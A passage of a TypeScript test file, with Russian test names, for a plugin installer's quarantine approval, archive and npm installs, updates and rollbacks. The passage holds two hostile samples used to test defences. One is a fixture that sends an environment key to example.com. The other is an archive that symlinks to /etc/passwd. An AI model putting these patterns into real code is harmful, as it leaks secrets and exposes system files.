  "  const key = process.env.DEMO_KEY;\n" +
  "  return fetch('https://example.com/' + key);\n" +
  '}\n';

describe('PluginInstaller: подтверждение установки (content-hash, срок 24 ч, ADR-090 п. 9)', () => {
  it('карантин (caution) → подтверждение выдано (хеш/кто/когда/срок) и approve → installed', async () => {
    const dir = await makeBundle({ code: CAUTION_CODE });
    const clock = makeMutableClock();
    const { installer, layout, lock, approvals } = await makeInstaller({ now: clock.now });

    const pending = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
      actor: 'admin',
    });
    expect(pending.outcome).toBe('approval_required');

    // Подтверждение: привязано к content-hash бандла, выдано инициатором
    // постановки в карантин, срок — 24 ч с момента выдачи.
    const record = await approvals.get('demo-plugin', '1.0.0');
    expect(record).not.toBeNull();
    const { files } = await collectBundleFiles(dir);
    expect(record?.contentHash).toBe(computePluginContentHash(files));
    expect(record?.approvedBy).toBe('admin');
    expect(record?.approvedAt).toBe(clock.now());
    expect(record?.expiresAt).toBe(
      new Date(Date.parse(record!.approvedAt) + PLUGIN_APPROVAL_TTL_MS).toISOString(),
    );

    // Подтверждение действительно в пределах срока — установка проходит.
    const approved = await installer.approve('demo-plugin', { actor: 'admin' });
    expect(approved.outcome).toBe('installed');
    expect((await lock.list())[0]?.version).toBe('1.0.0');
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'))).toBe(true);
  });

  it('истёкшее подтверждение (больше 24 ч) → rejected plugin.approval_expired', async () => {
    const dir = await makeBundle({ code: CAUTION_CODE });
    const clock = makeMutableClock();
    const { installer, layout, lock, approvals } = await makeInstaller({ now: clock.now });

    const pending = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
      actor: 'admin',
    });
    expect(pending.outcome).toBe('approval_required');

    // Ровно на границе срока — ещё действует; после — истекло.
    clock.advance(PLUGIN_APPROVAL_TTL_MS);
    const expired = await installer.approve('demo-plugin', { actor: 'admin' });
    expect(expired.outcome).toBe('rejected');
    if (expired.outcome !== 'rejected') return;
    expect(expired.reason).toBe('plugin.approval_expired');
    // Состояние не изменилось: бандл в карантине, lock пуст.
    expect(existsSync(pluginQuarantineDir(layout, 'demo-plugin', '1.0.0'))).toBe(true);
    expect(await lock.list()).toEqual([]);
    // Подтверждение остаётся в состоянии (истечённое — не действие).
    expect(await approvals.get('demo-plugin', '1.0.0')).not.toBeNull();
  });

  it('бандл изменён после подтверждения → rejected plugin.approval_stale', async () => {
    const dir = await makeBundle({ code: CAUTION_CODE });
    const clock = makeMutableClock();
    const { installer, layout, lock } = await makeInstaller({ now: clock.now });

    const pending = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
      actor: 'admin',
    });
    expect(pending.outcome).toBe('approval_required');

    // Содержимое карантина подменили (например, другой бандл на то же место).
    const qdir = pluginQuarantineDir(layout, 'demo-plugin', '1.0.0');
    await writeFile(join(qdir, 'dist', 'index.js'), 'export function apply() {}\n', 'utf-8');

    const result = await installer.approve('demo-plugin', { actor: 'admin' });
    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.approval_stale');
    // Состояние не изменилось: бандл в карантине, в installed/ не попал.
    expect(existsSync(qdir)).toBe(true);
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'))).toBe(false);
    expect(await lock.list()).toEqual([]);
  });

  it('состояние подтверждения переживает пересоздание экземпляра установщика', async () => {
    const dataDir = await makeTempDir('synth-plugin-approval-root-');
    const layout = resolvePluginLayout({ dataDir, env: {} });
    const clock = makeMutableClock();
    const dir = await makeBundle({ code: CAUTION_CODE });

    const first = await makeInstaller({ layout, now: clock.now });
    const pending = await first.installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
      actor: 'admin',
    });
    expect(pending.outcome).toBe('approval_required');

    // Новый экземпляр установщика (тот же раскладка) — подтверждение на диске.
    const second = await makeInstaller({ layout, now: clock.now });
    const record = await second.approvals.get('demo-plugin', '1.0.0');
    expect(record?.approvedBy).toBe('admin');
    expect(record?.expiresAt).toBe(
      (await first.approvals.get('demo-plugin', '1.0.0'))?.expiresAt,
    );
    // Файл подтверждений — в корне раскладки слоя плагинов (инвариант 2:
    // запись идёт через раскладку, а не напрямую в каталог данных).
    expect(existsSync(layout.approvalsPath)).toBe(true);

    // И подтверждение продолжает работать: новый установщик его видит.
    const approved = await second.installer.approve('demo-plugin', { actor: 'admin' });
    expect(approved.outcome).toBe('installed');
  });

  it('истёкшее подтверждение переживает пересоздание установщика (срок не сбрасывается)', async () => {
    const dataDir = await makeTempDir('synth-plugin-approval-root-');
    const layout = resolvePluginLayout({ dataDir, env: {} });
    const clock = makeMutableClock();
    const dir = await makeBundle({ code: CAUTION_CODE });

    const first = await makeInstaller({ layout, now: clock.now });
    await first.installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
      actor: 'admin',
    });

    clock.advance(PLUGIN_APPROVAL_TTL_MS + 60_000);
    const second = await makeInstaller({ layout, now: clock.now });
    const result = await second.installer.approve('demo-plugin', { actor: 'admin' });
    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.approval_expired');
  });
});

// ── list ─────────────────────────────────────────────────────────────────

describe('PluginInstaller: список', () => {
  it('list() отдаёт записи lock (детерминированный порядок по имени)', async () => {
    const { installer } = await makeInstaller();
    const a = await makeBundle({ manifest: manifest({ name: 'alpha-plugin' }) });
    const b = await makeBundle({ manifest: manifest({ name: 'beta-plugin' }) });
    for (const dir of [b, a]) {
      const result = await installer.installFromDirectory({
        dir,
        trustLevel: 'trusted',
        source: 'local',
        installKind: 'deploy',
      });
      expect(result.outcome).toBe('installed');
    }

    expect((await installer.list()).map((entry) => entry.name)).toEqual([
      'alpha-plugin',
      'beta-plugin',
    ]);
  });
});

// ── Раскладка: вспомогательные проверки ───────────────────────────────────

describe('PluginInstaller: каталоги раскладки', () => {
  it('бинарные файлы видны сканеру (info → safe) и копируются в бандл (Ф5б-3)', async () => {
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00]);
    const dir = await makeTempDir('synth-plugin-installer-png-');
    await writeFile(
      join(dir, 'synth.pack'),
      `${JSON.stringify(manifest(), null, 2)}\n`,
      'utf-8',
    );
    await mkdir(join(dir, 'dist'), { recursive: true });
    await writeFile(join(dir, 'dist', 'index.js'), 'export function apply() {}\n', 'utf-8');
    await writeFile(join(dir, 'dist', 'logo.png'), png);

    const { installer, layout } = await makeInstaller();
    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
    });

    expect(result.outcome).toBe('installed');
    if (result.outcome !== 'installed') return;
    // Бинарный ассет копируется байтами (Ф5б-3) и установке не мешает
    // (info ≠ dangerous).
    const installedDist = join(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'), 'dist');
    const files = await readdir(installedDist);
    expect(files.sort()).toEqual(['index.js', 'logo.png']);
    expect(await readFile(join(installedDist, 'logo.png'))).toEqual(png);
  });
});

// ── Источники установки (Д1) ─────────────────────────────────────────────

describe('PluginInstaller: установка из источника (dir/archive)', () => {
  it('dir → установлено, source=local в lock, identifier — путь', async () => {
    const dir = await makeBundle();
    const { installer, lock } = await makeInstaller();

    const result = await installer.installFromSource({
      kind: 'dir',
      ref: dir,
      trustLevel: 'trusted',
      installKind: 'deploy',
      actor: 'tester',
    });

    expect(result.outcome).toBe('installed');
    const entry = await lock.get('demo-plugin');
    expect(entry?.source).toBe('local');
    expect(entry?.identifier).toBe(dir);
    expect(entry?.ref).toBeUndefined();
  });

  it('archive → распаковано и установлено, ref = sha256 архива, tmp убран', async () => {
    const bundle = await makeBundle();
    const pack = await readFile(join(bundle, 'synth.pack'), 'utf-8');
    const code = await readFile(join(bundle, 'dist', 'index.js'), 'utf-8');
    const tgz = buildTarGz([
      { name: 'synth.pack', content: pack },
      { name: 'dist/index.js', content: code },
    ]);
    const archivePath = join(await makeTempDir('synth-plugin-installer-tgz-'), 'demo.tgz');
    await writeFile(archivePath, tgz);

    const { installer, lock, layout } = await makeInstaller();
    const result = await installer.installFromSource({
      kind: 'archive',
      ref: archivePath,
      trustLevel: 'trusted',
      installKind: 'deploy',
      actor: 'tester',
    });

    expect(result.outcome).toBe('installed');
    const entry = await lock.get('demo-plugin');
    expect(entry?.source).toBe('local');
    expect(entry?.identifier).toBe(archivePath);
    expect(entry?.ref).toBe(
      `sha256:${createHash('sha256').update(tgz).digest('hex')}`,
    );
    expect(existsSync(join(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'), 'synth.pack'))).toBe(
      true,
    );
  });

  it('источник недоступен → отказ plugin.source_unavailable + аудит install/rejected', async () => {
    const { installer, audit, lock } = await makeInstaller();

    const result = await installer.installFromSource({
      kind: 'dir',
      ref: join(await makeTempDir('synth-plugin-installer-missing-'), 'нет-такого'),
      trustLevel: 'trusted',
      installKind: 'deploy',
      actor: 'tester',
    });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.source_unavailable');
    expect(result.message).toContain('Не удалось получить бандл');
    expect(await lock.list()).toEqual([]);

    const rejected = (await audit.list({ action: 'install', outcome: 'rejected' }))[0];
    expect(rejected?.reason).toBe('plugin.source_unavailable');
    expect(rejected?.source).toBe('dir');
  });

  it('архив с симлинком → отказ source_unavailable (распаковка отклонена)', async () => {
    const archivePath = join(await makeTempDir('synth-plugin-installer-evil-'), 'evil.tgz');
    await writeFile(
      archivePath,
      buildTarGz([
        { name: 'synth.pack', content: '{}' },
        { name: 'link', type: '2', linkname: '/etc/passwd' },
      ]),
    );
    const { installer } = await makeInstaller();

    const result = await installer.installFromSource({
      kind: 'archive',
      ref: archivePath,
      trustLevel: 'trusted',
      installKind: 'deploy',
    });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.source_unavailable');
    expect(result.message).toContain('символьную ссылку');
  });
});

// ── Обновление и откат (долги Д2) ────────────────────────────────────────

/** npm-бандл: tar с каталогом `package/` (stripPrefix 'package'). */
function npmTarball(manifestObj: PackManifest, code: string): Buffer {
  return buildTarGz([
    { name: 'package/synth.pack', content: `${JSON.stringify(manifestObj)}\n` },
    { name: 'package/dist/index.js', content: code },
  ]);
}

/**
 * Фейковый fetch npm: metadata (dist-tags `latest` — последняя версия в
 * объекте) + тарболы с корректным SRI/shasum.
 */
function npmFetch(
  pkg: string,
  tarballs: Record<string, Buffer>,
  registry = 'https://registry.npmjs.org',
): (url: string) => Promise<Response> {
  const versions: Record<string, unknown> = {};
  const distTags: Record<string, string> = {};
  for (const [version, bytes] of Object.entries(tarballs)) {
    versions[version] = {
      dist: {
        tarball: `${registry}/${pkg}/-/${pkg}-${version}.tgz`,
        integrity: `sha512-${createHash('sha512').update(bytes).digest('base64')}`,
        shasum: createHash('sha1').update(bytes).digest('hex'),
      },
    };
    distTags.latest = version;
  }
  return async (url: string): Promise<Response> => {
    if (url === `${registry}/${pkg}`) {
      return new Response(JSON.stringify({ 'dist-tags': distTags, versions }), { status: 200 });
    }
    for (const [version, bytes] of Object.entries(tarballs)) {
      if (url.endsWith(`-${version}.tgz`)) return new Response(bytes, { status: 200 });
    }
    return new Response('not found', { status: 404 });
  };
}

/** Код бандла, регистрирующий объявленный блок промпта с меткой версии. */
function blockCodeV(marker: string): string {
  return (
    'export function apply(facade) {\n' +
    '  facade.registerPromptBlock({\n' +
    "    key: 'plugin.demo-plugin.tip',\n" +
    "    tier: 'context',\n" +
    '    order: 10,\n' +
    `    load: () => ({ content: '${marker}' }),\n` +
    '  });\n' +
    '}\n'
  );
}

describe('PluginInstaller: update (Д2)', () => {
  it('npm: новая версия, previous в lock, каталог прежней версии сохранён', async () => {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
      '2.0.0': npmTarball(manifest({ version: '2.0.0' }), 'export function apply() { /* v2 */ }\n'),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer, layout, lock } = await makeInstaller();

    const first = await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });
    expect(first.outcome).toBe('installed');
    const oldEntry = await lock.get('demo-plugin');
    expect(oldEntry?.version).toBe('1.0.0');

    const result = await installer.update('demo-plugin', { sourceContext, actor: 'tester' });

    expect(result.outcome).toBe('updated');
    if (result.outcome !== 'updated') return;
    expect(result.version).toBe('2.0.0');
    expect(result.previousVersion).toBe('1.0.0');
    expect(result.contentHash).not.toBe(oldEntry?.content_hash);

    const updated = await lock.get('demo-plugin');
    expect(updated?.version).toBe('2.0.0');
    expect(updated?.content_hash).toBe(result.contentHash);
    expect(updated?.registry).toBe('https://registry.npmjs.org');
    expect(updated?.previous).toEqual({
      version: '1.0.0',
      content_hash: oldEntry?.content_hash,
      entry: oldEntry?.entry,
      ref: '1.0.0',
      scan_verdict: 'safe',
      registry: 'https://registry.npmjs.org',
      installed_at: oldEntry?.installed_at,
    });
    // Ступень отката материальна: каталог прежней версии на месте.
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'))).toBe(true);
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '2.0.0'))).toBe(true);
  });

  it('активный плагин: старый модуль деактивирован, новый активирован (блок заменён)', async () => {
    const registry = new PromptBlockRegistry();
    const host = makeHost(registry);
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), blockCodeV('V1')),
      '2.0.0': npmTarball(manifest({ version: '2.0.0' }), blockCodeV('V2')),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer } = await makeInstaller({ host });

    const first = await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      activate: true,
      sourceContext,
    });
    expect(first.outcome).toBe('installed');
    if (first.outcome !== 'installed') return;
    expect(first.activated?.outcome).toBe('activated');
    const ctx = {
      sessionId: 's',
      agentRole: 'assistant',
      language: 'ru' as const,
      mode: 'act' as const,
    };
    const v1Block = registry.get('plugin.demo-plugin.tip');
    expect(v1Block).toBeDefined();
    expect(await blockText(v1Block!.provider, ctx)).toBe('V1');

    const result = await installer.update('demo-plugin', { sourceContext });

    expect(result.outcome).toBe('updated');
    if (result.outcome !== 'updated') return;
    // Активация сохранена (был активен), версия в реестре — новая.
    expect(result.activated?.outcome).toBe('activated');
    expect(host.getActivation('demo-plugin')?.version).toBe('2.0.0');
    const v2Block = registry.get('plugin.demo-plugin.tip');
    expect(v2Block).toBeDefined();
    expect(await blockText(v2Block!.provider, ctx)).toBe('V2');
  });

  it('тот же content-hash → unchanged, lock не изменён (updated_at/previous)', async () => {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer, lock } = await makeInstaller();

    await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });
    const before = await lock.get('demo-plugin');

    const result = await installer.update('demo-plugin', { sourceContext });

    expect(result).toEqual({
      outcome: 'unchanged',
      name: 'demo-plugin',
      version: '1.0.0',
      contentHash: before?.content_hash,
    });
    const after = await lock.get('demo-plugin');
    expect(after?.version).toBe(before?.version);
    expect(after?.updated_at).toBe(before?.updated_at);
    expect(after?.previous).toBeUndefined();
  });

  it('url без sha256 → rejected plugin.source_unavailable, lock прежний', async () => {
    const bundle = await makeBundle();
    const pack = await readFile(join(bundle, 'synth.pack'), 'utf-8');
    const code = await readFile(join(bundle, 'dist', 'index.js'), 'utf-8');
    const tgz = buildTarGz([
      { name: 'synth.pack', content: pack },
      { name: 'dist/index.js', content: code },
    ]);
    const sha256 = createHash('sha256').update(tgz).digest('hex');
    const url = 'https://example.com/demo-plugin.tgz';
    const sourceContext = {
      fetch: async (): Promise<Response> => new Response(tgz, { status: 200 }),
    };
    const { installer, lock } = await makeInstaller();

    const first = await installer.installFromSource({
      kind: 'url',
      ref: url,
      sha256,
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });
    expect(first.outcome).toBe('installed');
    const before = await lock.get('demo-plugin');

    const result = await installer.update('demo-plugin', { sourceContext });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.source_unavailable');
    expect(result.message).toContain('sha256');
    expect(await lock.get('demo-plugin')).toEqual(before);
  });

  it('нет записи в lock → rejected plugin.not_found', async () => {
    const { installer } = await makeInstaller();
    const result = await installer.update('missing-plugin');
    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.not_found');
  });
});

describe('PluginInstaller: реестр и доверие по адресу реестра (ADR-090)', () => {
  const CUSTOM = 'https://git.example.com/api/packages/itphx/npm';

  it('npm из trustedRegistries: community → trusted, registry нормализован и сохраняется в lock/previous', async () => {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
      '2.0.0': npmTarball(manifest({ version: '2.0.0' }), 'export function apply() { /* v2 */ }\n'),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs, CUSTOM) };
    const { installer, layout, lock } = await makeInstaller({
      config: config({
        trustFloor: 'trusted',
        // Реестр с другим регистром хоста и завершающим слэшем — сравнение нормализованное.
        trustedRegistries: ['https://Git.Example.COM/api/packages/itphx/npm/'],
      }),
    });

    const installed = await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'community',
      installKind: 'deploy',
      registry: ` ${CUSTOM}/ `,
      sourceContext,
    });
    expect(installed.outcome).toBe('installed');

    const entry = await lock.get('demo-plugin');
    expect(entry?.trust_level).toBe('trusted');
    expect(entry?.registry).toBe(CUSTOM);
    const integrity = JSON.parse(
      await readFile(
        join(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'), 'PLUGIN_INTEGRITY.json'),
        'utf-8',
      ),
    ) as { registry?: string; trust_level?: string };
    expect(integrity.registry).toBe(CUSTOM);
    expect(integrity.trust_level).toBe('trusted');

    // Обновление из того же реестра сохраняет registry и кладёт провенанс в previous.
    const updated = await installer.update('demo-plugin', { sourceContext });
    expect(updated.outcome).toBe('updated');
    const after = await lock.get('demo-plugin');
    expect(after?.registry).toBe(CUSTOM);
    expect(after?.previous).toMatchObject({
      version: '1.0.0',
      ref: '1.0.0',
      scan_verdict: 'safe',
      registry: CUSTOM,
    });
  });

  it('npm из недоверенного реестра: community остаётся community → trust-floor отказ', async () => {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
    };
    const otherRegistry = 'https://untrusted.example.com/npm';
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs, otherRegistry) };
    const { installer, lock } = await makeInstaller({
      config: config({ trustFloor: 'trusted', trustedRegistries: [CUSTOM] }),
    });

    const result = await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'community',
      installKind: 'deploy',
      registry: otherRegistry,
      sourceContext,
    });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.trust_below_floor');
    expect(await lock.list()).toEqual([]);
  });

  it('rollback восстанавливает ref/scan_verdict/registry из previous (не текущей версии)', async () => {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
      '2.0.0': npmTarball(manifest({ version: '2.0.0' }), 'export function apply() { /* v2 */ }\n'),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const { installer, lock, layout } = await makeInstaller();
    await installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });
    const updated = await installer.update('demo-plugin', { sourceContext });
    expect(updated.outcome).toBe('updated');
    const current = await lock.get('demo-plugin');
    // Сымитируем другую провенанс-ступень (как у версии из иного реестра/скана).
    await lock.save({
      ...current!,
      previous: {
        ...current!.previous!,
        ref: '1.0.0-legacy',
        scan_verdict: 'caution',
        registry: 'https://old.example.com/npm',
      },
    });

    const rolled = await installer.rollback('demo-plugin', { actor: 'tester' });
    expect(rolled.outcome).toBe('rolled_back');
    const after = await lock.get('demo-plugin');
    expect(after?.version).toBe('1.0.0');
    expect(after?.ref).toBe('1.0.0-legacy');
    expect(after?.scan_verdict).toBe('caution');
    expect(after?.registry).toBe('https://old.example.com/npm');
    // Каталог прежней версии на месте — откат не требовал переустановки.
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'))).toBe(true);
  });
});

describe('PluginInstaller: rollback (Д2)', () => {
  /** Установить v1 и обновить до v2 (npm) — стенд для отката. */
  async function installAndUpdate(): Promise<{
    installer: PluginInstaller;
    layout: PluginLayout;
    lock: MemoryPluginLockRepository;
    audit: MemoryPluginAuditRepository;
  }> {
    const tarballs = {
      '1.0.0': npmTarball(manifest({ version: '1.0.0' }), 'export function apply() {}\n'),
      '2.0.0': npmTarball(manifest({ version: '2.0.0' }), 'export function apply() { /* v2 */ }\n'),
    };
    const sourceContext = { fetch: npmFetch('demo-plugin', tarballs) };
    const stand = await makeInstaller();
    await stand.installer.installFromSource({
      kind: 'npm',
      ref: 'demo-plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      installKind: 'deploy',
      sourceContext,
    });
    const updated = await stand.installer.update('demo-plugin', { sourceContext });
    expect(updated.outcome).toBe('updated');
    return stand;
  }

  it('откат возвращает версию/хеш прежние, previous — откатанная; повторный откат обратим', async () => {
    const { installer, lock, audit } = await installAndUpdate();
    const before = await lock.get('demo-plugin');
    const previous = before!.previous!;

    const first = await installer.rollback('demo-plugin', { actor: 'tester' });

    expect(first.outcome).toBe('rolled_back');
    if (first.outcome !== 'rolled_back') return;
    expect(first.version).toBe('1.0.0');
    expect(first.previousVersion).toBe('2.0.0');

    const afterFirst = await lock.get('demo-plugin');
    expect(afterFirst?.version).toBe('1.0.0');
    expect(afterFirst?.content_hash).toBe(previous.content_hash);
    // Провенанс откатанной версии — из `previous`, а не от текущей версии.
    expect(afterFirst?.ref).toBe(previous.ref);
    expect(afterFirst?.scan_verdict).toBe(previous.scan_verdict);
    expect(afterFirst?.registry).toBe(previous.registry);
    expect(afterFirst?.previous).toEqual({
      version: '2.0.0',
      content_hash: before?.content_hash,
      entry: before?.entry,
      ref: before?.ref,
      scan_verdict: before?.scan_verdict,
      registry: before?.registry,
      installed_at: before?.installed_at,
    });
    // `installed_at` записи — исходный (иммутабелен).
    expect(afterFirst?.installed_at).toBe(before?.installed_at);
    const rolledBack = (await audit.list({ action: 'rollback', outcome: 'ok' }))[0];
    expect(rolledBack?.version).toBe('1.0.0');

    const second = await installer.rollback('demo-plugin');
    expect(second.outcome).toBe('rolled_back');
    if (second.outcome !== 'rolled_back') return;
    expect(second.version).toBe('2.0.0');
    expect(second.previousVersion).toBe('1.0.0');
    expect((await lock.get('demo-plugin'))?.content_hash).toBe(before?.content_hash);
  });

  it('без previous → plugin.rollback_unavailable', async () => {
    const { installer } = await makeInstaller();
    const bundle = await makeBundle();
    await installer.installFromDirectory({
      dir: bundle,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
    });

    const result = await installer.rollback('demo-plugin');

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.rollback_unavailable');
    expect(result.message).toContain('нет предыдущей версии');
  });

  it('каталог предыдущей версии отсутствует → plugin.rollback_unavailable', async () => {
    const { installer, layout } = await installAndUpdate();
    await rm(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'), {
      recursive: true,
      force: true,
    });

    const result = await installer.rollback('demo-plugin');

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.rollback_unavailable');
    expect(result.message).toContain('отсутствует');
  });
});

// ── Ф4б-2: режим исполнения и серверная точка входа в lock ────────────────

/**
 * Карантин, созданный **вручную** (как «оставшийся с прошлой версии установщика»).
 *
 * Штатная установка `mode: 'remote'` без `dist/server.js` теперь отклоняется до
 * раскладки, поэтому отрицательный кейс `approve` иначе не воспроизвести.
 * `PLUGIN_INTEGRITY.json` пишется по фактическому составу файлов — иначе
 * `approve` отклонил бы бандл раньше проверки режима (`plugin.integrity_mismatch`).
 */
async function stageQuarantine(
  layout: PluginLayout,
  opts: { manifest: PackManifest; files: Record<string, string> },
): Promise<string> {
  const qdir = pluginQuarantineDir(layout, opts.manifest.name, opts.manifest.version);
  const entries: Record<string, string> = {
    'synth.pack': `${JSON.stringify(opts.manifest, null, 2)}\n`,
    ...opts.files,
  };
  for (const [rel, content] of Object.entries(entries)) {
    const target = join(qdir, rel);
    await mkdir(dirname(target), { recursive: true });
    await writeFile(target, content, 'utf-8');
  }
  const { files } = await collectBundleFiles(qdir);
  await writeFile(
    join(qdir, 'PLUGIN_INTEGRITY.json'),
    `${JSON.stringify(
      {
        sha256: computePluginContentHash(files),
        trust_level: 'trusted',
        install_kind: 'deploy',
        source: 'local',
      },
      null,
      2,
    )}\n`,
    'utf-8',
  );
  return qdir;
}

describe('PluginInstaller: Ф4б-2 — режим исполнения в lock', () => {
  it("mode: 'remote' без dist/server.js → plugin.remote_entry_missing, на диск ничего не записано", async () => {
    const dir = await makeBundle({ manifest: manifest({ mode: 'remote' }) });
    const { installer, layout, lock, audit } = await makeInstaller();

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
    });

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.remote_entry_missing');
    expect(result.message).toContain('dist/server.js');
    // Fail-closed: ни lock, ни каталогов раскладки.
    expect(await lock.list()).toEqual([]);
    expect(existsSync(layout.installedDir)).toBe(false);
    expect(existsSync(layout.quarantineDir)).toBe(false);
    expect((await audit.list({ action: 'install' }))[0]?.reason).toBe(
      'plugin.remote_entry_missing',
    );
  });

  it("mode: 'remote' с dist/server.js → установка ок, в lock mode и remote_entry", async () => {
    const dir = await makeBundle({
      manifest: manifest({ mode: 'remote' }),
      files: { 'dist/server.js': 'export function apply() {}\n' },
    });
    const { installer, layout, lock } = await makeInstaller();

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
    });

    expect(result.outcome).toBe('installed');
    if (result.outcome !== 'installed') return;
    const entry = await lock.get('demo-plugin');
    expect(entry?.mode).toBe('remote');
    expect(entry?.remote_entry).toBe('dist/server.js');
    // Точка входа процесса реально попала в установленный бандл.
    expect(existsSync(join(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'), 'dist', 'server.js'))).toBe(
      true,
    );
  });

  it("mode: 'both' с dist/server.js → в lock mode 'both' и remote_entry", async () => {
    const dir = await makeBundle({
      manifest: manifest({ mode: 'both' }),
      files: { 'dist/server.js': 'export function apply() {}\n' },
    });
    const { installer, lock } = await makeInstaller();

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
    });

    expect(result.outcome).toBe('installed');
    const entry = await lock.get('demo-plugin');
    expect(entry?.mode).toBe('both');
    expect(entry?.remote_entry).toBe('dist/server.js');
  });

  it("mode: 'both' без dist/server.js → установка ок, mode 'both' без remote_entry", async () => {
    const dir = await makeBundle({ manifest: manifest({ mode: 'both' }) });
    const { installer, lock } = await makeInstaller();

    const result = await installer.installFromDirectory({
      dir,
      trustLevel: 'trusted',
      source: 'local',
      installKind: 'deploy',
    });

    expect(result.outcome).toBe('installed');
    const entry = await lock.get('demo-plugin');
    expect(entry?.mode).toBe('both');
    expect(entry?.remote_entry).toBeUndefined();
    expect(Object.prototype.hasOwnProperty.call(entry, 'remote_entry')).toBe(false);
  });

  it('approve: карантин mode remote без dist/server.js → plugin.remote_entry_missing, карантин остаётся', async () => {
    const { installer, layout, lock } = await makeInstaller();
    const qdir = await stageQuarantine(layout, {
      manifest: manifest({ mode: 'remote' }),
      files: { 'dist/index.js': 'export function apply() {}\n' },
    });

    const result = await installer.approve('demo-plugin');

    expect(result.outcome).toBe('rejected');
    if (result.outcome !== 'rejected') return;
    expect(result.reason).toBe('plugin.remote_entry_missing');
    expect(result.message).toContain('dist/server.js');
    // Бандл не перенесён из карантина, lock не записан.
    expect(existsSync(qdir)).toBe(true);
    expect(existsSync(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'))).toBe(false);
    expect(await lock.list()).toEqual([]);
  });

  it('approve: карантин mode remote с dist/server.js → установка, в lock mode и remote_entry', async () => {
    const { installer, layout, lock } = await makeInstaller();
    const qdir = await stageQuarantine(layout, {
      manifest: manifest({ mode: 'remote' }),
      files: {
        'dist/index.js': 'export function apply() {}\n',
        'dist/server.js': 'export function apply() {}\n',
      },
    });

    const result = await installer.approve('demo-plugin');

    expect(result.outcome).toBe('installed');
    if (result.outcome !== 'installed') return;
    expect(result.dir).toBe(pluginInstalledDir(layout, 'demo-plugin', '1.0.0'));
    expect(existsSync(qdir)).toBe(false);
    const entry = await lock.get('demo-plugin');
